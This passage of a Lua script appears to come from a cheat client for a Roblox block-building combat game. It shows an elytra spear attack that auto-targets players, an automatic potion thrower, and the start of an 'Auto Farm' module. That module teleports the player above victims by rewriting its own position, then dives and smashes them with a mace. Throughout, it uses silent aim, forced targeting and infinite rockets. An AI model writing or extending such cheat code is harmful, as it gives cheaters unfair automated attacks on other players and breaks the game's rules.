SP.plan, SP.planTick = NAV.findRoute(body, goal), tick
end
local sidePlan = SP.plan
local gv = goal - body
local avoidingSide = SP.steer(state, body, tick, gv.Magnitude)
if avoidingSide then
SP.look(SP.avoidYaw, SP.avoidPitch)
elseif sidePlan.mode ~= "direct" then
SP.look(sidePlan.yaw, sidePlan.pitch)
else
local gy, gp = NAV.yawPitch(gv.Magnitude > 0.05 and gv.Unit or Vector3.new(0, 0, -1))
SP.look(gy, math.clamp(gp, -math.rad(10), math.rad(35)))
end
SP.boost(state, tick, spearSlot)
local lateral = Vector3.new(pos.X - target.feet.X, 0, pos.Z - target.feet.Z):Dot(SP.axis)
if lateral >= SP.SIDE_DIST - 3 or tick - SP.phaseTick >= SP.SIDE_MAX_TICKS then
SP.phase, SP.closing, SP.turnTick = "approach", false, tick
SP.plan = nil
end
return
end

-- ---- away: fly on past the player, level off, then turn back after TURN_DIST blocks ----
if SP.phase == "away" then
local avoiding = SP.steer(state, body, tick, 1e9)
if avoiding then
SP.look(SP.avoidYaw, SP.avoidPitch)
else
local pitch = math.clamp(math.atan2((target.feet.Y + (target.height or 1.8) * 0.5) - body.Y, 12), -math.rad(8), math.rad(25))
local down = World.blockRay(body, Vector3.new(0, -1, 0), 3, {"Solid"})
if down then pitch = math.max(pitch, math.rad(20)) end
local up = World.blockRay(body, Vector3.new(0, 1, 0), 4, {"Solid"})
if up then pitch = math.min(pitch, 0) end
SP.look(SP.awayYaw, pitch)
end
SP.boost(state, tick, spearSlot)
if dist3 >= SP.TURN_DIST or tick - SP.awayTick >= SP.AWAY_MAX_TICKS then
SP.phase, SP.closing, SP.turnTick = "approach", false, tick
SP.plan = nil
end
return
end

-- ---- approach: turn onto the player, boost, use the spear when in reach ----
if not SP.plan or tick - SP.planTick >= NAV.replan then
SP.plan, SP.planTick = NAV.findRoute(body, predicted + Vector3.new(0, (target.height or 1.8) * 0.5, 0)), tick
end
local plan = SP.plan
local avoiding = SP.steer(state, body, tick, (predicted - body).Magnitude)
local open = plan.mode == "direct" and not avoiding
if avoiding then
aimYaw, aimPitch = SP.avoidYaw, SP.avoidPitch
elseif plan.mode ~= "direct" then
aimYaw, aimPitch = plan.yaw, plan.pitch
end
if plan.mode == "back" then
SP.blocked = SP.blocked + 1
if SP.blocked > 120 then K.spearStop("Stopped: there is no way through to that player") return end
else
SP.blocked = 0
end
-- too low and still falling away from the player: lift the nose so the dive does not end in the ground
if vel.Y < -0.05 and dist3 > 6 and World.blockRay(body, Vector3.new(0, -1, 0), 2.5, {"Solid"}) then
aimPitch = math.max(aimPitch, math.rad(10))
end
local near = open and SP.closing and dist3 <= SP.COMMIT_DIST
if near then
SP.look(SP.lastYaw, SP.lastPitch)
else
SP.look(aimYaw, aimPitch)
SP.lastYaw, SP.lastPitch = aimYaw, aimPitch
end
SP.boost(state, tick, spearSlot)

local toward = speed > 0.2 and vel.Unit:Dot((predicted + Vector3.new(0, (target.height or 1.8) * 0.5, 0)) - body) or 0
if not SP.closing then
if toward > 0.1 or tick - SP.turnTick > SP.TURN_MAX_TICKS then SP.closing = true end
return
end

-- past the player: keep the heading and start the away leg
if toward < -0.05 then
SP.phase, SP.awayTick, SP.awayYaw = "away", tick, (aimYaw)
if speed > 0.2 then SP.awayYaw = NAV.yawPitch(vel.Unit) end
SP.avoidUntil = nil
return
end

-- contact bookkeeping for the no-contact timeout (the use button is already held)
if open and eye and speed >= SP.MIN_JAB_SPEED and not targetWebbed(target) then
local dir = getBestAimPointAndAngles(eye, target)
local hitDist = World.rayBox(eye, dir, target.feet, target.height, 0, target.width)
if hitDist and hitDist <= SP.REACH + math.min(speed * SP.LEAD_TICKS, 3) and NAV.rayClear(eye, eye + dir * hitDist) then
SP.contact(tick)
end
end
end

function K.spearStart()
if not isAlive() then return end
if K.farmOn then notify("Elytra Spear", "Turn Auto Farm off first") return end
if not queueReady("Elytra Spear") then return end
local target = getClosestTarget(SP.PICK_RANGE, SP.PICK_CONE, true)
if not target or not target.model then
notify("Elytra Spear", "Look at a player first")
return
end
local missing = {}
if not findSpearSlot() then table.insert(missing, "spear (hotbar)") end
if K.spearMode ~= "Infinite Rockets" and not getFireworkSlot() then table.insert(missing, "fireworks (hotbar)") end
local worn = Hands.inv.armor and Hands.inv.armor.chest
if not (worn and worn.id == "elytra") and not findAnySlot(function(it) return it.id == "elytra" end) then
table.insert(missing, "elytra")
end
if #missing > 0 then
notify("Elytra Spear", "Missing: " .. table.concat(missing, ", "))
return
end
if targetWebbed(target) then
notify("Elytra Spear", "That player is inside a web")
return
end
if NAV.roofed(target.feet + Vector3.new(0, target.height or 1.8, 0), 4) then
notify("Elytra Spear", "That player is under a roof")
return
end
local myPos = Controller.state and Controller.state.pos
if not myPos or NAV.roofed(myPos + Vector3.new(0, 1.9, 0), 4) then
notify("Elytra Spear", "There is a roof above you")
return
end
K.spearStop(nil, true)
if K.elyStop then K.elyStop() end
if K.tmStop then K.tmStop() end
EL.navSide = nil
local tick = Controller.tickCount
SP.slot = nil
SP.prevSlot = Hands.inv.selected
SP.startTick = tick
SP.lastJab = tick
SP.jabs = 0
SP.stuck = 0
SP.feet, SP.trackTick = target.feet, tick
SP.vel = Vector3.new(0, 0, 0)
SP.resetCycle(tick)
K.spearTarget = target.id
if cart and cart.btn then cart.btn.Text = "SPEAR: ON" end
end

function K.spearToggle()
if K.spearTarget then K.spearStop("Elytra spear stopped") else K.spearStart() end
end

table.insert(Controller.beforeTick, math.min(2, #Controller.beforeTick + 1), K.guard("Elytra Spear", SP.tick))
Log("INFO", "feature registered: Elytra Spear")
end




K.potionBusy = false
K.potionJob = nil
K.potionBtnOn = false
K.POTION_ORDER = {"swiftness", "strength", "fire_resistance"}
K.POTION_NAMES = {swiftness = "Speed", strength = "Strength", fire_resistance = "Fire Resistance"}
K.POTION_EFFECT = {swiftness = {"speed", "swiftness"}, strength = {"strength"}, fire_resistance = {"fire_resistance"}}
K.potionRetry = {}
K.potionWarn = {}
K.lastPotionThrow = {swiftness = 0, strength = 0, fire_resistance = 0}

pcall(function()
local module = require(Shared.Systems.StatusEffects)
if type(module) == "table" and type(module.decode) == "function" then K.statusEffects = module end
end)

local function isPotion(stack, potionType)
return stack ~= nil and stack.id == "splash_potion" and stack.potion == potionType
end

local function findPotionInHotbar(potionType)
for i = 1, 9 do
if isPotion(hotbarAt(i), potionType) then return i end
end
return nil
end

local function findPotionInInventory(potionType)
local inventory = Hands.inv and Hands.inv.inventory
if type(inventory) ~= "table" then return nil end
for k, item in pairs(inventory) do
if type(k) == "number" and isPotion(item, potionType) then return k end
end
return nil
end


local function effectNameMatches(value, names)
if type(value) ~= "string" then return false end
value = value:lower()
for _, name in ipairs(names) do
if value:find(name, 1, true) then return true end
end
return false
end

local function potionEffectActive(potionType)
local raw = LP:GetAttribute("Effects")
if type(raw) ~= "string" or raw == "" then return false end
local names = K.POTION_EFFECT[potionType] or {potionType}
if K.statusEffects then
local ok, effects = pcall(K.statusEffects.decode, raw)
if ok and type(effects) == "table" then
for key, e in pairs(effects) do
local label = key
if type(e) == "table" then label = e.id or e.name or e.type or e.effect or key end
if effectNameMatches(tostring(key), names) or effectNameMatches(tostring(label), names) then
if type(e) ~= "table" or (e.ticks or 1) > 0 then return true end
end
end
return false
end
end
for _, name in ipairs(names) do
if raw:find(name, 1, true) then return true end
end
return false
end

K.potionAttempts = K.potionAttempts or {}

local function selectedPotionTypes(dueOnly)
local list = {}
for _, potionType in ipairs(K.POTION_ORDER) do
if K.potionPick[potionType] then
if not dueOnly then
table.insert(list, potionType)
elseif potionEffectActive(potionType) then
K.potionAttempts[potionType] = 0
elseif (K.potionAttempts[potionType] or 0) >= 3 then
if tick() - (K.potionWarn[potionType] or -100) > 30 then
K.potionWarn[potionType] = tick()
notify("Potions", (K.POTION_NAMES[potionType] or potionType) .. " did not apply after 3 throws, so Auto Potion paused it. Toggle Auto Potion off and on to retry.")
end
elseif tick() - K.lastPotionThrow[potionType] >= 3 and tick() >= (K.potionRetry[potionType] or 0) then
table.insert(list, potionType)
end
end
end
return list
end


local function pickParkingSlots(count, reserved, prevSlot)
local slots = {}
for i = 1, 9 do
if not reserved[i] and hotbarAt(i) == nil then table.insert(slots, i) end
end
local order = {prevSlot}
for i = 1, 9 do
if i ~= prevSlot then table.insert(order, i) end
end
for _, i in ipairs(order) do
if #slots >= count then break end
if not reserved[i] and hotbarAt(i) ~= nil then table.insert(slots, i) end
end
while #slots > count do table.remove(slots) end
return slots
end

local function throwPotions(types)
if K.potionBusy or not isAlive() then return end
K.potionBusy = true
local previous = Hands.inv.selected
local order = {}
for i, t in ipairs(K.POTION_ORDER) do order[t] = i end
local list, pending, reserved, missing, parked = {}, {}, {}, {}, {}

local ok, err = pcall(function()
for _, potionType in ipairs(types) do
local hotbarSlot = findPotionInHotbar(potionType)
if hotbarSlot then
table.insert(list, {slot = hotbarSlot, type = potionType})
reserved[hotbarSlot] = true
else
local index = findPotionInInventory(potionType)
if index then
table.insert(pending, {type = potionType, invSlot = index + 10})
else
table.insert(missing, potionType)
end
end
end

if #pending > 0 then
local targets = pickParkingSlots(#pending, reserved, previous)
Net.send({a = "inv", op = "open"})
task.wait(0.08)
for i, move in ipairs(pending) do
local slot = targets[i]
if slot then
Net.send({a = "inv", op = "key", slot = move.invSlot, target = slot})
table.insert(parked, {slot = slot, invSlot = move.invSlot, type = move.type})
else
table.insert(missing, move.type)
end
end
waitFor(function()
for _, p in ipairs(parked) do
if not isPotion(hotbarAt(p.slot), p.type) then return false end
end
return true
end, 1.0)
Net.send({a = "inv", op = "close"})
for _, p in ipairs(parked) do
if isPotion(hotbarAt(p.slot), p.type) then
p.landed = true
table.insert(list, {slot = p.slot, type = p.type})
else
table.insert(missing, p.type)
end
end
end

if #list > 0 then
table.sort(list, function(a, b) return order[a.type] < order[b.type] end)
K.potionJob = {items = list, idx = 1, tries = 0, started = os.clock(), prev = previous}
waitFor(function() return K.potionJob == nil end, 5)
K.potionJob = nil
for _, e in ipairs(list) do
if e.done then
K.lastPotionThrow[e.type] = tick()
K.potionAttempts[e.type] = (K.potionAttempts[e.type] or 0) + 1
else
table.insert(missing, e.type)
end
end
end

local back = {}
for _, p in ipairs(parked) do
if p.landed then table.insert(back, p) end
end
if #back > 0 then
Net.send({a = "inv", op = "open"})
task.wait(0.08)
for _, p in ipairs(back) do
Net.send({a = "inv", op = "key", slot = p.invSlot, target = p.slot})
end
task.wait(0.15)
Net.send({a = "inv", op = "close"})
end
end)
if not ok then Log("ERROR", "potions: " .. tostring(err)) end

for _, potionType in ipairs(missing) do
K.potionRetry[potionType] = tick() + 10
if tick() - (K.potionWarn[potionType] or -100) > 30 then
K.potionWarn[potionType] = tick()
notify("Potions", (K.POTION_NAMES[potionType] or potionType) .. " was not thrown: not found or the move failed")
end
end
K.potionBusy = false
end


local function onPotionTick(state)
local job = K.potionJob
if not job then return end
if not state or not isAlive() or not u116_queue or os.clock() - job.started > 5 then
K.potionJob = nil
return
end
local item = job.items[job.idx]
if not item then
if job.prev and Hands.inv.selected ~= job.prev then u116_queue.select = job.prev end
K.potionJob = nil
return
end
local tick = Controller.tickCount
if job.sentAt then
local stack = hotbarAt(item.slot)
local gone = stack == nil or not isPotion(stack, item.type) or (stack.count or 1) < item.startCount
if gone then
item.done = true
job.idx = job.idx + 1
job.sentAt = nil
job.tries = 0
job.readyTick = nil
elseif os.clock() - job.sentAt > (job.resendAfter or 0.6) then
job.sentAt = nil
job.tries = job.tries + 1
if job.tries >= 2 then
job.idx = job.idx + 1
job.tries = 0
job.readyTick = nil
end
end
return
end
local stack = hotbarAt(item.slot)
if not isPotion(stack, item.type) then
job.idx = job.idx + 1
job.readyTick = nil
return
end
if Hands.using and not item.stopped then
item.stopped = true
pcall(Hands.stopUsing, false)
job.readyTick = tick + 1
return
end
if Hands.inv.selected ~= item.slot then
u116_queue.select = item.slot
job.readyTick = tick + 1
return
end
if job.readyTick and tick < job.readyTick then return end
item.startCount = stack.count or 1
silentLook(Controller.yaw, -math.rad(89))
u116_queue.uses = (u116_queue.uses or 0) + 1
job.sentAt = os.clock()
job.resendAfter = math.max(0.6, K.pingSeconds() * 2 + 0.3)
end

table.insert(Controller.beforeTick, 1, K.guard("Potions", onPotionTick))
Log("INFO", "feature registered: Potions")

function K.throwSelectedPotions()
local list = selectedPotionTypes(false)
if #list == 0 then
notify("Potions", "Pick a potion in Use Potions first")
return
end
if xbowJob or shieldJob or gapJob or clutchJob or webJob or maceJob or pearlJob or K.sideJob() then return end
for _, potionType in ipairs(list) do
K.lastPotionThrow[potionType] = 0
K.potionAttempts[potionType] = 0
end
throwPotions(list)
end

-- Auto Farm (Combat tab > Farming Modules). Teleport up above a target, equip elytra, dive with infinite boost,
-- unequip, smash, repeat. Needs a mace, an elytra and a chestplate.
-- Handoff: UI is K.farmOn / K.farmMethod, defined right above the Sword PVP section.
-- While K.farmOn is true every other feature stands down: K.sideJob() returns true (blocks Auto Mace, gaps,
-- web, pearl, xbow, potions, wind charge, lunge), Water Clutch and Auto Elytra Glide check K.farmOn,
-- Elytra Mace / Trident Mace are cancelled each tick. Low health: retreat far up, eat a gap through gapJob, resume.
do
local FARM = {
HEIGHT = 20,
ELY_HEIGHT = 25,
STEP = 8,
FLEE_STEP = 12,
UNEQUIP_TICKS = 3,
UNEQUIP_MIN = 7,
SETTLE_TICKS = 2,
MIN_CLEAR = 14,
MAX_RANGE = 800,
HOLD_SECONDS = 10,
HIT_SECONDS = 30,
SKIP_SECONDS = 8,
REACH = 3.2,
BUSY_SECONDS = 3,
MAX_ALIGNS = 2,
WARM_TICKS = 6,
LOW_HEARTS = 6,
RESUME_HEARTS = 8,
FLEE_HEIGHT = 120,
FLEE_DIST = 350,
FLEE_AIR = 40,
FLEE_SAFE = 150,
EAT_TRIES = 3,
REBIND_SECONDS = 2,
}
local F = {
stunHold = nil,
liftDest = nil,
fleeDest = nil,
landDest = nil,
phaseTick = 0,
lastJump = -100,
swapTry = -100,
lastPos = nil,
gearCheck = 0,
gearOk = true,
gearMsg = "",
phase = "pick",
active = false,
lifted = false,
target = nil,
since = 0,
hits = 0,
pending = nil,
watched = false,
holdPos = nil,
holdSince = 0,
dropTick = 0,
smashed = false,
smashTick = 0,
aligns = 0,
busySince = nil,
warmUntil = 0,
nextPick = 0,
lastBind = 0,
retreatAt = 0,
recoverUntil = 0,
eatTries = 0,
eatStarted = false,
eatBegan = 0,
samples = {},
skip = {},
said = {},
}

local function farmSay(key, text, gap)
local now = os.clock()
if now - (F.said[key] or -1e9) < gap then return end
F.said[key] = now
if not K.loading then notify("Auto Farm", text) end
end

local function farmSetPos(state, dest)
state.pos = dest
state.prev = dest
state.vel = Vector3.new(0, 0, 0)
state.fallDistance = 0
state.gliding = false
state.onGround = false
end

local function farmStep(state, dest, step)
local delta = dest - state.pos
local dist = delta.Magnitude
if dist <= 0.05 then return true end
if dist <= step then
farmSetPos(state, dest)
F.lifted = true
return true
end
farmSetPos(state, state.pos + delta.Unit * step)
F.lifted = true
return false
end

local function farmFreeze(state)
if not F.lifted then return end
if not F.holdPos then F.holdPos = state.pos end
farmSetPos(state, F.holdPos)
end

local function farmHeight(t)
return tonumber(t.height) or (Config and tonumber(Config.HEIGHT)) or 1.8
end

local function farmHeadroom(feet, height)
local reach = math.max(FARM.HEIGHT, FARM.ELY_HEIGHT) + 2
local hit = World.blockRay(feet + Vector3.new(0, height, 0), Vector3.new(0, 1, 0), reach, {"Solid"})
return hit and hit.dist or reach
end

local function farmLift(state)
local floor = World.blockRay(state.pos + Vector3.new(0, 0.3, 0), Vector3.new(0, -1, 0), 8, {"Solid"})
if floor then
local up = math.min(FARM.HEIGHT, farmHeadroom(state.pos, 1.8) - 1.5)
if up < 2 then return end
F.liftDest = state.pos + Vector3.new(0, up, 0)
return
end
F.lifted = true
F.holdPos = state.pos
end

local function farmRise(state)
if not F.liftDest then return false end
if farmStep(state, F.liftDest, FARM.STEP) then
F.liftDest = nil
F.holdPos = state.pos
end
return true
end

local function farmFlee(state)
local origin = state.pos
local threats = {}
local away = Vector3.new(0, 0, 0)
for _, t in ipairs(World.targets()) do
if t.feet and not (t.model and K.isOwnerModel(t.model)) then
table.insert(threats, t.feet)
local d = Vector3.new(origin.X - t.feet.X, 0, origin.Z - t.feet.Z)
local m = math.max(d.Magnitude, 1)
away = away + d / (m * m)
end
end
local dirs = {}
if away.Magnitude > 1e-6 then table.insert(dirs, away.Unit) end
for i = 0, 7 do
local a = i * math.pi / 4
table.insert(dirs, Vector3.new(math.cos(a), 0, math.sin(a)))
end
local best, bestScore = nil, -1
for _, dir in ipairs(dirs) do
local px, pz = origin.X + dir.X * FARM.FLEE_DIST, origin.Z + dir.Z * FARM.FLEE_DIST
local top = Vector3.new(px, origin.Y + FARM.FLEE_HEIGHT, pz)
local hit = World.blockRay(top, Vector3.new(0, -1, 0), FARM.FLEE_HEIGHT + 400, {"Solid"})
if hit and hit.pos then
local spot = Vector3.new(px, hit.pos.Y + FARM.FLEE_AIR, pz)
local nearest = math.huge
for _, f in ipairs(threats) do
local d = (f - spot).Magnitude
if d < nearest then nearest = d end
end
if nearest > bestScore then best, bestScore = spot, nearest end
end
end
if best and bestScore >= FARM.FLEE_SAFE then
F.fleeDest, F.lifted, F.holdPos = best, true, state.pos
return
end
local ceiling = World.blockRay(state.pos + Vector3.new(0, 1.8, 0), Vector3.new(0, 1, 0), FARM.FLEE_HEIGHT + 2, {"Solid"})
local up = ceiling and (ceiling.dist - 2) or FARM.FLEE_HEIGHT
if up >= 30 then
F.fleeDest = state.pos + Vector3.new(0, math.min(up, FARM.FLEE_HEIGHT), 0)
F.lifted = true
end
F.holdPos = F.lifted and state.pos or nil
end

local function farmInWeb(t)
local cells = webCells()
if next(cells) == nil then return false end
local h = farmHeight(t)
for _, dy in ipairs({0.05, h * 0.5, h - 0.05}) do
local p = t.feet + Vector3.new(0, dy, 0)
if cells[math.floor(p.X) .. "," .. math.floor(p.Y) .. "," .. math.floor(p.Z)] then return true end
end
return false
end

local function farmAlive(t)
local model = t.model
if not model or not model.Parent then return false end
local alive = model:GetAttribute("Alive")
local hp = model:GetAttribute("Health")
return alive ~= false and (type(hp) ~= "number" or hp > 0)
end

local function farmFallTicks(distance, vy)
local d, n = 0, 0
vy = vy or 0
while d < distance and n < 200 do
vy = (vy - 0.08) * 0.98
d = d - vy
n = n + 1
end
return n
end

local function farmSample(tick)
local seen = {}
for _, t in ipairs(World.targets()) do
if t.id ~= nil and t.feet then
seen[t.id] = true
local s = F.samples[t.id]
if not s then
F.samples[t.id] = {feet = t.feet, tick = tick, vel = Vector3.new(0, 0, 0)}
else
local dt = tick - s.tick
if dt >= 1 then
local v = (t.feet - s.feet) * (20 / dt)
if v.Magnitude > 120 then v = Vector3.new(0, 0, 0) end
s.vel = s.vel:Lerp(v, 0.6)
s.feet, s.tick = t.feet, tick
end
end
end
end
for id in pairs(F.samples) do
if not seen[id] then F.samples[id] = nil end
end
end

local function farmPredict(t, ticks)
local s = F.samples[t.id]
local vel = s and s.vel or Vector3.new(0, 0, 0)
local lead = math.clamp(ticks / 20 + K.pingSeconds() * 0.5, 0, 2.5)
local dx, dy, dz = vel.X, vel.Y, vel.Z
if math.sqrt(dx * dx + dz * dz) < 0.8 then dx, dz = 0, 0 end
if math.abs(dy) < 3 then dy = 0 end
local disp = Vector3.new(dx * lead, dy * lead, dz * lead)
if disp.Magnitude > 0.05 then
local from = t.feet + Vector3.new(0, farmHeight(t) * 0.5, 0)
local hit = World.blockRay(from, disp.Unit, disp.Magnitude + 0.4, {"Solid"})
if hit then disp = disp.Unit * math.max(0, hit.dist - 0.4) end
end
return t.feet + disp
end

local function farmPick(state)
local now = os.clock()
local best, bestBucket, bestDist = nil, math.huge, math.huge
for _, t in ipairs(World.targets()) do
if t.model and t.feet and t.id ~= nil and not K.isOwnerModel(t.model) and (F.skip[t.id] or 0) <= now and farmAlive(t) then
local dist = (t.feet - state.pos).Magnitude
if dist <= FARM.MAX_RANGE then
local s = F.samples[t.id]
local speed = s and s.vel.Magnitude or 0
if speed < 0.8 then speed = 0 end
local bucket = math.floor(speed / 1.5)
if (bucket < bestBucket or (bucket == bestBucket and dist < bestDist)) and not farmInWeb(t) and farmHeadroom(t.feet, farmHeight(t)) >= FARM.MIN_CLEAR then
best, bestBucket, bestDist = t, bucket, dist
end
end
end
end
return best
end

local function farmMace(fall)
local density, breach, any
for i = 1, 9 do
local item = hotbarAt(i)
if type(item) == "table" and item.id == "mace" then
any = any or i
if maceEnch(item, "density") > 0 or maceEnch(item, "wind_burst") > 0 then density = density or i end
if maceEnch(item, "breach") > 0 then breach = breach or i end
end
end
local method = K.farmMethod
if method == "Breach Mace" then return breach or density or any end
if method == "Density Mace" then return density or breach or any end
if fall > 5.5 and density then return density end
if breach and fall <= 5.5 then return breach end
return density or breach or any
end

local function farmReach(eye, t, vy)
local aimDir, aimYaw, aimPitch = getBestAimPointAndAngles(eye, t)
local hitDist = World.rayBox(eye, aimDir, t.feet, t.height, 0, t.width)
if not hitDist then
local halfW = (t.width or Config.WIDTH or 0.6) * 0.5
local top = t.feet.Y + (t.height or Config.HEIGHT or 1.8)
if math.abs(eye.X - t.feet.X) <= halfW and math.abs(eye.Z - t.feet.Z) <= halfW and eye.Y >= t.feet.Y and eye.Y <= top then
hitDist = 0
else
return nil
end
end
local speed = math.max(0, -(tonumber(vy) or 0))
local limit = math.min(K.MACE_REACH - 0.2, math.max(FARM.REACH, speed + 0.4))
if hitDist > limit then return nil end
local wall = World.blockRay(eye, aimDir, math.max(hitDist, 0.05), {"Solid"})
if wall and wall.dist < hitDist then return nil end
return aimYaw, aimPitch
end

local function farmWatch(t)
F.watched = true
local hp = t.model:GetAttribute("Health")
if type(hp) == "number" then
F.pending = {id = t.id, hp = hp, till = os.clock() + math.max(1, K.pingSeconds() * 2 + 0.6)}
else
F.hits = F.hits + 1
end
end

local function farmCheckHit(t)
local p = F.pending
if not p then return end
if not t or p.id ~= t.id then
F.pending = nil
return
end
local hp = t.model:GetAttribute("Health")
if t.model:GetAttribute("Alive") == false or (type(hp) == "number" and hp < p.hp - 0.01) then
F.hits, F.pending = F.hits + 1, nil
elseif os.clock() > p.till then
F.pending = nil
end
end

local function farmSmash(state, t, aimYaw, aimPitch)
local tick = Controller.tickCount
if tick - K.lastSmashTick < 6 then return 0 end
local slot = farmMace(tonumber(state.fallDistance) or 0)
if not slot then return 0 end
local current = Hands.inv.selected
local followUp = false
if K.slam then
if os.clock() < K.slam.at and os.clock() - K.slam.started < 1 then return 0 end
K.slam = nil
followUp = true
elseif t.model:GetAttribute("Using") == "shield" and (K.stunLock[t.id] or 0) <= tick then
local axe = getShieldBreakSlot()
if axe then
K.slamPrev = current
if current ~= axe then u116_queue.select = axe end
silentLook(aimYaw, aimPitch)
u116_queue.attacks = 1
forceTarget(t)
K.stunLock[t.id] = tick + 40
K.slam = {at = os.clock() + 0.1, started = os.clock()}
maceJob = {untilTick = tick + 4}
return 1
end
end
local returnSlot = followUp and K.slamPrev or current
K.slamPrev = nil
farmWatch(t)
if slot ~= current then
u116_queue.select = slot
if returnSlot and returnSlot ~= slot then K.pendingRestore = {slot = returnSlot, tick = tick + 1} end
end
silentLook(aimYaw, aimPitch)
u116_queue.attacks = 1
forceTarget(t)
K.lastSmashTick = tick
K.maceUsed = true
maceJob = {untilTick = tick + 3}
return 2
end

local function farmBusy(phase)
local using = Hands.using
if phase == "ascend" or phase == "equip" or phase == "glide" or phase == "dive" or phase == "strike" then using = nil end
return using or xbowJob or shieldJob or gapJob or clutchJob or webJob or pearlJob or K.potionJob ~= nil or K.potionBusy == true
end

local function farmUnstick()
if Hands.using then pcall(Hands.stopUsing, false) end
pcall(Input.setVirtual, "use", false)
if gapJob and F.phase ~= "eat" and F.phase ~= "recover" then pcall(finishGap, gapJob) end
xbowJob, shieldJob, clutchJob, webJob, pearlJob = nil, nil, nil, nil, nil
K.potionJob, K.potionBusy = nil, false
end

local function farmDropTarget(skip)
if skip and F.target ~= nil then F.skip[F.target] = os.clock() + FARM.SKIP_SECONDS end
F.target, F.pending, F.holdPos, F.smashed, F.watched = nil, nil, nil, false, false
F.stunHold = nil
F.phase = "pick"
end

local function farmLand(state)
if state and isAlive() and F.lifted and not F.landDest then
local hit = World.blockRay(state.pos + Vector3.new(0, 0.3, 0), Vector3.new(0, -1, 0), 1000, {"Solid"})
if hit then
F.landDest = Vector3.new(state.pos.X, hit.pos.Y + 0.02, state.pos.Z)
else
state.fallDistance = 0
F.lifted = false
end
elseif not F.landDest then
F.lifted = false
end
F.holdPos, F.busySince = nil, nil
F.liftDest, F.fleeDest = nil, nil
F.eatStarted = false
F.phase = F.target ~= nil and "ascend" or "pick"
end

local function farmStop(state)
F.active = false
local chest = Hands.inv.armor and Hands.inv.armor.chest
if chest ~= nil and chest.id == "elytra" then pcall(swapChestArmor, false, false) end
farmLand(state)
F.phase, F.target, F.pending = "pick", nil, nil
F.smashed, F.watched = false, false
F.said = {}
table.clear(F.samples)
end

local function farmResume(now)
F.since = F.since + (now - F.retreatAt)
F.holdPos, F.fleeDest = nil, nil
F.eatStarted = false
F.phase = F.target ~= nil and "ascend" or "pick"
end

local function farmEat(state, now)
local hp = ownHealth()
local hearts = hp and hp / 2 or nil
if F.phase ~= "eat" and F.phase ~= "recover" then
if not hearts or hearts > FARM.LOW_HEARTS then return false end
if not findHotbarSlot(isGapStack) then
farmSay("gap", "Put golden apples in your hotbar!", 15)
return false
end
F.retreatAt, F.eatTries, F.eatStarted = now, 0, false
farmFlee(state)
F.phase = "eat"
farmSay("flee", "Low health, retreating to eat", 6)
end
if F.fleeDest then
if farmStep(state, F.fleeDest, FARM.FLEE_STEP) then F.fleeDest = nil end
F.holdPos = state.pos
return true
end
farmFreeze(state)
if F.phase == "eat" then
if not F.eatStarted then
if gapJob then return true end
local slot = findHotbarSlot(isGapStack)
if not slot then
farmResume(now)
return true
end
gapJob = {slot = slot, prevSlot = Hands.inv.selected, phase = 1, nextTick = Controller.tickCount}
F.eatStarted, F.eatBegan = true, now
F.eatTries = F.eatTries + 1
elseif gapJob then
if now - F.eatBegan > 6 then pcall(finishGap, gapJob) end
else
F.phase, F.recoverUntil = "recover", now + 6
end
return true
end
if hearts and hearts >= FARM.RESUME_HEARTS then
farmResume(now)
elseif now >= F.recoverUntil then
if F.eatTries < FARM.EAT_TRIES and findHotbarSlot(isGapStack) then
F.phase, F.eatStarted = "eat", false
else
farmResume(now)
end
end
return true
end

local function farmWearingElytra()
local chest = Hands.inv.armor and Hands.inv.armor.chest
return chest ~= nil and chest.id == "elytra"
end

local function farmGearOk()
local wearing = farmWearingElytra()
if not wearing and not findAnySlot(function(it) return it.id == "elytra" end) then
return false, "Put an elytra in your inventory"
end
local chest = Hands.inv.armor and Hands.inv.armor.chest
local plate = findAnySlot(function(it)
local def = defOf(it)
return def ~= nil and def.kind == "armor" and def.slot == "chest"
end)
if not plate and (wearing or chest == nil) then
return false, "Put a chestplate in your inventory"
end
return true, ""
end

local function farmPlanEly(t)
local h = farmHeight(t)
local room0 = farmHeadroom(t.feet, h)
if room0 < FARM.MIN_CLEAR then return nil end
local top = math.min(FARM.ELY_HEIGHT, h + room0 - 1.5)
local pred = farmPredict(t, 8 + top / 2)
local room = farmHeadroom(pred, h)
if room < FARM.MIN_CLEAR then pred, room = t.feet, room0 end
top = math.min(FARM.ELY_HEIGHT, h + room - 1.5)
return Vector3.new(pred.X, pred.Y + top, pred.Z)
end

local function farmIntercept(t, from, speed)
local s = F.samples[t.id]
local vel = s and s.vel or Vector3.new(0, 0, 0)
local dx, dy, dz = vel.X, vel.Y, vel.Z
if math.sqrt(dx * dx + dz * dz) < 0.8 then dx, dz = 0, 0 end
if math.abs(dy) < 3 then dy = 0 end
local h = farmHeight(t)
local pred = t.feet
for _ = 1, 3 do
local dist = (pred + Vector3.new(0, h * 0.5, 0) - from).Magnitude
local lead = math.clamp(dist / math.max(speed, 1.0) / 20 + K.pingSeconds() * 0.5, 0, 3)
local disp = Vector3.new(dx * lead, dy * lead, dz * lead)
if disp.Magnitude > 0.05 then
local hit = World.blockRay(t.feet + Vector3.new(0, h * 0.5, 0), disp.Unit, disp.Magnitude + 0.4, {"Solid"})
if hit then disp = disp.Unit * math.max(0, hit.dist - 0.4) end
end
pred = t.feet + disp
end
return pred
end

local function farmHoldMace(state)
if K.pendingRestore or u116_queue.select then return end
local slot = farmMace(20)
if slot and Hands.inv.selected ~= slot then u116_queue.select = slot end
end

local function farmCycle(state, t, tick, now)
local phase = F.phase

if phase == "ascend" then
F.liftDest = nil
local dest = farmPlanEly(t)
if not dest then
farmFreeze(state)
return
end
if not farmWearingElytra() and tick - F.swapTry >= 6 then
F.swapTry = tick
swapChestArmor(true, false)
end
local far = (dest - state.pos).Magnitude > 40
local arrived = farmStep(state, dest, far and FARM.FLEE_STEP or FARM.STEP)
F.holdPos = state.pos
if not arrived then return end
F.dropTick, F.phaseTick, F.lastJump = tick, tick, -100
F.smashed, F.watched, F.aligns = false, false, 0
F.stunHold, F.lastPos = nil, nil
F.phase = farmWearingElytra() and "glide" or "equip"
return
end

if not F.smashed and K.lastSmashTick >= F.dropTick then
F.smashed, F.smashTick = true, K.lastSmashTick
if not F.watched then farmWatch(t) end
end
if F.smashed then
if tick - F.smashTick >= FARM.SETTLE_TICKS then F.phase = "ascend" end
return
end

if phase == "equip" then
if farmWearingElytra() then
F.phase, F.phaseTick = "glide", tick
return
end
local dest = farmPlanEly(t)
if dest then
farmStep(state, dest, FARM.STEP)
F.holdPos = state.pos
else
farmFreeze(state)
end
if tick - F.phaseTick > 40 then
farmSay("ely", "Could not equip the elytra", 8)
